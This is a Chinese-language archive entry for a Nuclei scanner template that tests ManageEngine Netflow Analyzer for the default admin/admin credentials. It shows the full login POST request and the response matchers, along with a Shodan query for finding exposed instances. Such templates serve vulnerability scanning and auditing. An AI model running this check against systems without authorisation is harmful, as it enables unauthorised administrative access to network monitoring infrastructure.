---
title: 'netflow-default-login: Netflow Analyzer - Default Login'
cve: ''
severity: 高危
type: ''
vendor: zohocorp
product: Netflow Analyzer
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/netflow/netflow-default-login.yaml
biupoc_url: https://poc.biu.life/ti/8zM-0JjV0KnUPiNbC5Xw99y5LOXbJ96VWbFnq94vWyuFpRTOeIAnYeWadV21jAvSfcc2AVnpykrYY5Y8V5qXH1HaUBfs
references:
- https://www.manageengine.com/products/netflow/help/accessing-web-client.html
- https://www.tenable.com/plugins/nessus/81822
- https://pitstop.manageengine.com/portal/en/community/topic/problem-with-default-login
- https://s4e.io/tools/manageengine-netflow-analyzer-default-login-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.2
- https://manageengine.optrics.com/download/netflow-analyzer/NetFlowAnalyzer-User-Guide.pdf
- https://www.manageengine.com/products/netflow/help/how-to-reset-password.html
---

# netflow-default-login: Netflow Analyzer - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8zM-0JjV0KnUPiNbC5Xw99y5LOXbJ96VWbFnq94vWyuFpRTOeIAnYeWadV21jAvSfcc2AVnpykrYY5Y8V5qXH1HaUBfs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Netflow Analyzer
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Netflow Analyzer default login was discovered.

## PoC

```yaml
id: netflow-default-login

info:
  name: Netflow Analyzer - Default Login
  author: DhiyaneshDK
  severity: high
  description: |
    Netflow Analyzer default login was discovered.
  classification:
    cpe: cpe:2.3:a:zohocorp:manageengine_netflow_analyzer:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: zohocorp
    product: manageengine_netflow_analyzer
    shodan-query: html:"Login - Netflow Analyzer"
  tags: default-login,netflow,misconfig,vuln

http:
  - raw:
      - |
        POST /netflow/jspui/j_security_check HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        radiusUserEnabled=false&AUTHRULE_NAME=Authenticator&j_username={{username}}&j_password={{password}}&Submit=Login

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        part: set_cookie
        words:
          - "NFA_Jsession="
          - "JSESSIONID"
        condition: or

      - type: word
        part: location
        words:
          - "/netflow;jsessionid"
# digest: 490a004630440220779ae5c43ad3d574f5112d3472e0067904f9a03a428137a8953a3e37e82611c9022076dcba5ed16b5e6c1236affb3c315f0f4af235a7a844c6b337c5c8a581afb65b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_netflow-default-login-netflow-analyzer-default-login.yaml`](../../pocs/2025/2025_netflow-default-login-netflow-analyzer-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/netflow/netflow-default-login.yaml
- https://www.manageengine.com/products/netflow/help/accessing-web-client.html
- https://www.tenable.com/plugins/nessus/81822
- https://pitstop.manageengine.com/portal/en/community/topic/problem-with-default-login
- https://s4e.io/tools/manageengine-netflow-analyzer-default-login-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.2
- https://manageengine.optrics.com/download/netflow-analyzer/NetFlowAnalyzer-User-Guide.pdf
- https://www.manageengine.com/products/netflow/help/how-to-reset-password.html
